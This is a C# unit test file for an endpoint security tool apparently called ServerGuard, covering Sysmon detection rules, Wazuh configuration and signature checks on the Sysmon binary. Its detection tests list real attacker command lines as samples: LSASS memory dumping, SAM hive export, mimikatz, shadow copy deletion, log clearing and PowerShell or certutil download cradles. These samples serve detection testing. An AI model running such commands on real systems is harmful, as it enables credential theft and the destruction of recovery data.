using System.IO.Compression;
using System.Runtime.Versioning;
using Microsoft.Extensions.Logging.Abstractions;
using ServerGuard.Agent.Telemetry;
using ServerGuard.Core.Security;
using ServerGuard.Core.Telemetry;
using ServerGuard.Infrastructure.Agents;
using ServerGuard.Infrastructure.Security;
using ServerGuard.Infrastructure.Storage;
using ServerGuard.Telemetry;

namespace ServerGuard.Core.Tests;

public class SysmonRuleTests
{
    private static readonly DateTimeOffset T = new(2026, 12, 8, 10, 0, 0, TimeSpan.Zero);

    private static string? Proc(string image, string cmd, string parent = @"C:\Windows\explorer.exe") =>
        SysmonRules.Match(new SysmonEvent(1, T, 1, image, parent, cmd));

    private static string? Lsass(string source, string access, IReadOnlyCollection<string>? allow = null) =>
        SysmonRules.Match(new SysmonEvent(1, T, 10, SourceImage: source, TargetImage: @"C:\Windows\system32\lsass.exe", GrantedAccess: access), allow);

    [Fact]
    public void Lsass_memory_reads_are_caught_except_trusted_readers()
    {
        Assert.Equal(SysmonRules.LsassAccess, Lsass(@"C:\Users\bob\Downloads\m.exe", "0x1010"));
        Assert.Equal(SysmonRules.LsassAccess, Lsass(@"C:\Windows\System32\taskmgr.exe", "0x1FFFFF")); // Task Manager "create dump file"
        Assert.Null(Lsass(@"C:\Users\bob\Downloads\m.exe", "0x1000")); // query only, no memory read
        Assert.Null(Lsass(@"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe", "0x1FFFFF"));
        Assert.Equal(SysmonRules.LsassAccess, Lsass(@"C:\Users\bob\MsMpEng.exe", "0x1410")); // trusted name from the wrong folder
        Assert.Null(Lsass(@"D:\Tools\backup-agent.exe", "0x1410", ["backup-agent.exe"]));
        Assert.Null(Lsass(@"D:\Tools\backup-agent.exe", "0x1410", [@"d:\tools\backup-agent.exe"]));
        Assert.Equal(SysmonRules.LsassThread, SysmonRules.Match(new SysmonEvent(1, T, 8, SourceImage: @"C:\x.exe", TargetImage: @"C:\Windows\System32\lsass.exe")));
        Assert.Null(SysmonRules.Match(new SysmonEvent(1, T, 8, SourceImage: @"C:\x.exe", TargetImage: @"C:\Windows\System32\notepad.exe")));
        Assert.Equal(0x1410, SysmonRules.Mask("0x1410"));
        Assert.Equal(0, SysmonRules.Mask("bad"));
    }

    [Fact]
    public void Command_lines_of_known_attacks_are_caught()
    {
        const string ps = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
        Assert.Equal(SysmonRules.CredentialTool, Proc(@"C:\Windows\System32\rundll32.exe", @"rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 624 C:\temp\l.dmp full"));
        Assert.Equal(SysmonRules.CredentialTool, Proc(@"C:\t\procdump64.exe", "procdump64.exe -accepteula -ma lsass.exe l.dmp"));
        Assert.Equal(SysmonRules.CredentialTool, Proc(@"C:\Windows\System32\reg.exe", @"reg save HKLM\SAM C:\t\sam"));
        Assert.Equal(SysmonRules.CredentialTool, Proc(@"C:\t\mimikatz.exe", "mimikatz.exe"));
        Assert.Equal(SysmonRules.ShadowDelete, Proc(@"C:\Windows\System32\vssadmin.exe", "vssadmin.exe Delete Shadows /All /Quiet"));
        Assert.Equal(SysmonRules.ShadowDelete, Proc(@"C:\Windows\System32\bcdedit.exe", "bcdedit /set {default} recoveryenabled No"));
        Assert.Equal(SysmonRules.LogClear, Proc(@"C:\Windows\System32\wevtutil.exe", "wevtutil cl Security"));
        Assert.Equal(SysmonRules.DownloadCradle, Proc(@"C:\Windows\System32\certutil.exe", "certutil -urlcache -split -f http://x/a.exe a.exe"));
        Assert.Equal(SysmonRules.DownloadCradle, Proc(ps, "powershell IEX (New-Object Net.WebClient).DownloadString('http://x/a')"));
        Assert.Equal(SysmonRules.OfficeShell, Proc(@"C:\Windows\System32\cmd.exe", "cmd /c whoami", @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"));
        Assert.Equal(SysmonRules.AddAdmin, Proc(@"C:\Windows\System32\net.exe", "net localgroup administrators bob /add"));
        var encoded = "powershell.exe -NoP -enc " + new string('A', 60);
        Assert.Equal(SysmonRules.EncodedPowerShell, Proc(ps, encoded));
        Assert.Null(Proc(ps, encoded, @"C:\Program Files\ServerGuard\Agent\ServerGuard.Agent.exe")); // our own agent
        Assert.Null(Proc(ps, "powershell.exe -enc short"));
        Assert.Null(Proc(@"C:\Windows\System32\notepad.exe", @"notepad C:\temp\vssadmin notes.txt"));
        Assert.Null(Proc(@"C:\Windows\System32\cmd.exe", "cmd /c dir", @"C:\Windows\explorer.exe"));
    }

    [Fact]
    public void Drivers_tampering_and_hits()
    {
        Assert.Equal(SysmonRules.UnsignedDriver, SysmonRules.Match(new SysmonEvent(1, T, 6, ImageLoaded: @"C:\t\x.sys", Signed: "false")));
        Assert.Equal(SysmonRules.UnsignedDriver, SysmonRules.Match(new SysmonEvent(1, T, 6, ImageLoaded: @"C:\t\x.sys", Signed: "true", SignatureStatus: "Expired")));
        Assert.Null(SysmonRules.Match(new SysmonEvent(1, T, 6, ImageLoaded: @"C:\t\x.sys", Signed: "true", SignatureStatus: "Valid")));
        Assert.Equal(SysmonRules.ProcessTampering, SysmonRules.Match(new SysmonEvent(1, T, 25, Image: @"C:\x.exe")));
        Assert.Null(SysmonRules.Match(new SysmonEvent(1, T, 3, Image: @"C:\x.exe")));

        var hit = SysmonRules.Hit(new SysmonEvent(1, T, 1, @"C:\a.exe", @"C:\p.exe", new string('x', 3000), "CORP\\bob"), SysmonRules.LogClear);
        Assert.Equal("high", hit.Severity);
        Assert.Equal(1501, hit.Detail!.Length);
        var lsass = SysmonRules.Hit(new SysmonEvent(1, T, 10, SourceImage: @"C:\m.exe", TargetImage: @"C:\Windows\System32\lsass.exe", GrantedAccess: "0x1010"), SysmonRules.LsassAccess);
        Assert.Equal(@"C:\m.exe", lsass.Image);
        Assert.Equal("critical", lsass.Severity);
        Assert.Contains("0x1010", lsass.Detail);
    }
}

[SupportedOSPlatform("windows")]
public class SysmonAgentTests
{
    [Fact]
    public void Parses_events_and_compares_versions()
    {
        var (last, events) = SysmonManager.ParseEvents("noise\n{\"last\":42,\"events\":[{\"r\":41,\"at\":\"2026-12-08T10:00:00.0000000Z\",\"id\":1,\"Image\":\"C:\\\\a.exe\",\"CommandLine\":\"a -x\",\"User\":\"\"},{\"r\":42,\"id\":10,\"SourceImage\":\"C:\\\\m.exe\",\"GrantedAccess\":\"0x1010\"}]}");
        Assert.Equal(42, last);
        Assert.Equal(2, events.Count);
        Assert.Equal(@"C:\a.exe", events[0].Image);
        Assert.Null(events[0].User); // empty → null
        Assert.Equal("0x1010", events[1].GrantedAccess);
        Assert.Single(SysmonManager.ParseEvents("{\"last\":7,\"events\":{\"r\":7,\"id\":25}}").Events); // one event: PowerShell gives an object
        Assert.Equal((0, 0), (SysmonManager.ParseEvents("garbage").Last, SysmonManager.ParseEvents("{bad").Events.Count));

        Assert.True(SysmonManager.Older("15.0", "15.15"));
        Assert.False(SysmonManager.Older("15.15", "15.15"));
        Assert.False(SysmonManager.Older(null, "15.15"));
    }

    [Fact]
    public void Wazuh_block_is_added_once_and_removed_cleanly()
    {
        const string conf = "<ossec_config>\r\n  <client><server><address>10.0.0.5</address></server></client>\r\n</ossec_config>\r\n";
        var added = WazuhConfig.Apply(conf, true)!;
        Assert.Contains(WazuhConfig.Begin, added);
        Assert.Contains("Microsoft-Windows-Sysmon/Operational", added);
        Assert.True(WazuhConfig.Collects(added));
        Assert.DoesNotContain("\r\n\n", added.Replace("\r\n\r\n", "")); // keeps the file's line endings
        Assert.Null(WazuhConfig.Apply(added, true)); // already there
        var removed = WazuhConfig.Apply(added, false)!;
        Assert.Equal(conf, removed);
        Assert.Null(WazuhConfig.Apply(conf, false)); // nothing of ours to remove

        // The admin already collects the Sysmon log: leave the file alone.
        const string own = "<ossec_config><localfile><location>Microsoft-Windows-Sysmon/Operational</location></localfile></ossec_config>";
        Assert.Null(WazuhConfig.Apply(own, true));
        Assert.Null(WazuhConfig.Apply(own, false));
    }
}

internal sealed class FakeSignatures((bool, string) result) : ISignatureChecker
{
    public (bool Valid, string Signer) Check(string file) => result;
}

[Collection("JsonFile")]
[SupportedOSPlatform("windows")]
public class TelemetryServiceTests : IDisposable
{
    private const string Microsoft = "CN=Microsoft Corporation, O=Microsoft Corporation, L=Redmond, S=Washington, C=US";
    private readonly string _previous = JsonFile.DataDirectory;
    private readonly TempDir _dir = new();

    public TelemetryServiceTests() => JsonFile.DataDirectory = _dir.Path;

    public void Dispose()
    {
        JsonFile.DataDirectory = _previous;
        _dir.Dispose();
    }

    [Fact]
    public void Configs_are_checked()
    {
        SysmonConfigs.Validate(SysmonConfigs.Baseline);
        Assert.Empty(SysmonConfigs.MissingForDetection(SysmonConfigs.Baseline));
        Assert.Throws<ArgumentException>(() => SysmonConfigs.Validate("<Sysmon>"));
        Assert.Throws<ArgumentException>(() => SysmonConfigs.Validate("<Other schemaversion=\"4.90\"/>"));
        Assert.Throws<ArgumentException>(() => SysmonConfigs.Validate("<Sysmon/>"));
        Assert.Throws<ArgumentException>(() => SysmonConfigs.Validate("<!DOCTYPE x [<!ENTITY e \"x\">]><Sysmon schemaversion=\"4.90\">&e;</Sysmon>"));
        var narrow = "<Sysmon schemaversion=\"4.90\"><EventFiltering><ProcessCreate onmatch=\"exclude\"/><ProcessAccess onmatch=\"include\"/></EventFiltering></Sysmon>";
        SysmonConfigs.Validate(narrow);
        Assert.Equal(["lsass access (10)", "remote thread (8)", "driver load (6)"], SysmonConfigs.MissingForDetection(narrow));
    }

    [Fact]
    public void Orders_follow_scope()
    {
        var s = new SysmonSettings(Enabled: true, Excluded: ["PC9"], IncludeServers: false);
        Assert.True(TelemetryService.Wanted(s, "pc1", "Windows 11 Pro"));
        Assert.False(TelemetryService.Wanted(s, "pc9", "Windows 11 Pro"));
        Assert.False(TelemetryService.Wanted(s, "DC1", "Windows Server 2022 Standard"));
        Assert.False(TelemetryService.Wanted(s with { Enabled = false }, "pc1", null));
        Assert.False(TelemetryService.Wanted(s with { Only = ["PC2"] }, "pc1", null));
        Assert.True(TelemetryService.Wanted(s with { Only = ["PC2"] }, "pc2", null));

        var bin = new SysmonBinary("15.15", "ABC", 1, Microsoft, DateTimeOffset.UtcNow, "me", "upload");
        var o = TelemetryService.OrdersFor(s, bin, "pc1", null);
        Assert.Equal(SysmonConfigs.Sha256(SysmonConfigs.Baseline), o.ConfigSha256);
        Assert.Equal("ABC", o.BinarySha256);
        var ok = new AgentSysmonReport(true, true, true, "15.15", true, o.ConfigSha256, false, false, false, null, []);
        Assert.True(TelemetryService.Matches(o, ok));
        Assert.False(TelemetryService.Matches(o, ok with { ConfigSha256 = "old" }));
        Assert.False(TelemetryService.Matches(o, ok with { Version = "14.16" }));
        Assert.False(TelemetryService.Matches(o, ok with { Running = false }));
        Assert.True(TelemetryService.Matches(o with { Managed = false }, ok with { InstalledByServerGuard = false }));
        Assert.False(TelemetryService.Matches(o with { Managed = false }, ok));
        Assert.False(TelemetryService.Matches(o, null));
    }

    [Fact]
    public async Task Binary_must_be_a_Microsoft_signed_Sysmon()
    {
        var bad = new SysmonBinaryStore(new FakeSignatures((false, "signature not valid (0x800B0100)")), TimeProvider.System);
        var ex = await Assert.ThrowsAsync<ArgumentException>(() => bad.StoreAsync(new MemoryStream("MZ fake program"u8.ToArray()), "Sysmon64.exe", "me", "upload", default));
        Assert.Contains("not validly signed", ex.Message);

        var notMs = new SysmonBinaryStore(new FakeSignatures((true, "CN=Evil, O=Evil Ltd")), TimeProvider.System);
        ex = await Assert.ThrowsAsync<ArgumentException>(() => notMs.StoreAsync(new MemoryStream("MZ fake program"u8.ToArray()), "Sysmon64.exe", "me", "upload", default));
        Assert.Contains("must be signed by Microsoft", ex.Message);

        var ms = new SysmonBinaryStore(new FakeSignatures((true, Microsoft)), TimeProvider.System);
        ex = await Assert.ThrowsAsync<ArgumentException>(() => ms.StoreAsync(new MemoryStream("hello"u8.ToArray()), "x.exe", "me", "upload", default));
        Assert.Contains("not a Windows program", ex.Message);
        // A real Microsoft program that is not Sysmon.
        await using (var notepad = File.OpenRead(Path.Combine(Environment.SystemDirectory, "notepad.exe")))
            ex = await Assert.ThrowsAsync<ArgumentException>(() => ms.StoreAsync(notepad, "Sysmon64.exe", "me", "upload", default));
        Assert.Contains("not Sysmon", ex.Message);
        Assert.Null(ms.Current);

        // Zip without Sysmon64.exe.
        var zip = new MemoryStream();
        using (var a = new ZipArchive(zip, ZipArchiveMode.Create, leaveOpen: true)) a.CreateEntry("Sysmon.exe").Open().Dispose();
        zip.Position = 0;
        ex = await Assert.ThrowsAsync<ArgumentException>(() => ms.StoreAsync(zip, "Sysmon.zip", "me", "upload", default));
        Assert.Contains("not in this zip", ex.Message);
        Assert.Empty(System.IO.Directory.GetFiles(Path.GetDirectoryName(JsonFile.PathOf("telemetry", "x"))!, "*.tmp*"));
    }

    [Fact]
    public void WinTrust_checks_real_signatures()
    {
        var checker = new WinTrustChecker();
        var dotnet = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), "dotnet", "dotnet.exe");
        if (File.Exists(dotnet))
        {
            var (valid, signer) = checker.Check(dotnet);
            Assert.True(valid, signer);
            Assert.Contains("Microsoft Corporation", signer);
        }
        var unsigned = Path.Combine(_dir.Path, "unsigned.exe");
        File.WriteAllBytes(unsigned, "MZ not really a program"u8.ToArray());
        Assert.False(checker.Check(unsigned).Valid);
    }

    [Fact]
    public void Reports_raise_alerts_and_detections()
    {
        var agents = new AgentRegistry(new SecretBox(new FakeMachineProtector()), TimeProvider.System, NullLogger<AgentRegistry>.Instance);
        var alerts = BitLockerServiceTests.Alerts();
        var store = new DetectionStore();
        var bins = new SysmonBinaryStore(new FakeSignatures((true, Microsoft)), TimeProvider.System);
        var svc = new TelemetryService(agents, bins, alerts, store, TimeProvider.System);

        var ex = Assert.Throws<ArgumentException>(() => svc.SaveSettings(new SysmonSettings(Enabled: true)));
        Assert.Contains("Upload Sysmon64.exe", ex.Message);
        Assert.Throws<ArgumentException>(() => svc.SaveSettings(new SysmonSettings(MutedRules: ["nope"])));
        Assert.Throws<ArgumentException>(() => svc.SaveSettings(new SysmonSettings(WazuhManager: "a b")));
        var saved = svc.SaveSettings(new SysmonSettings(MutedRules: [SysmonRules.ProcessTampering], CustomConfig: "  ", WazuhManager: " wazuh.corp.local "));
        Assert.Null(saved.CustomConfig);
        Assert.Equal("wazuh.corp.local", saved.WazuhManager);

        var now = DateTimeOffset.UtcNow;
        svc.Accept("PC07", new AgentSysmonReport(true, true, true, "15.15", true, "x", true, true, true, null,
        [
            new SysmonHit(now, SysmonRules.LsassAccess, "critical", 10, @"C:\m.exe", null, @"C:\m.exe → lsass.exe (0x1010)", "CORP\\bob"),
            new SysmonHit(now, SysmonRules.LsassAccess, "critical", 10, @"C:\m.exe", null, "again", "CORP\\bob"),
            new SysmonHit(now, SysmonRules.ProcessTampering, "medium", 25, @"C:\app.exe", null, null, null),
        ]));
        var list = alerts.List(true);
        var a = Assert.Single(list, x => x.Key.StartsWith("sysmon:lsass-access:PC07:", StringComparison.Ordinal));
        Assert.Contains("(2x)", a.Title);
        Assert.DoesNotContain(list, x => x.Key.StartsWith("sysmon:process-tampering", StringComparison.Ordinal)); // muted
        Assert.Equal(3, store.List().Count(d => d.Kind.StartsWith("sysmon:", StringComparison.Ordinal))); // still recorded

        svc.Accept("PC08", new AgentSysmonReport(true, false, false, null, false, null, false, false, false, "Upload Sysmon64.exe on the Sysmon page first.", []));
        Assert.Contains(alerts.List(true), x => x.Key == "sysmon:PC08");
        svc.Accept("PC08", new AgentSysmonReport(true, true, true, "15.15", true, "x", false, false, false, null, []));
        Assert.DoesNotContain(alerts.List(true), x => x.Key == "sysmon:PC08");

        var ov = svc.Overview();
        Assert.Equal(3, ov.Hits.Count);
        Assert.Equal(2, Assert.Single(ov.Rules, r => r.Rule == SysmonRules.LsassAccess).Count);
        svc.ClearHits();
        Assert.Empty(svc.Overview().Hits);
    }
}
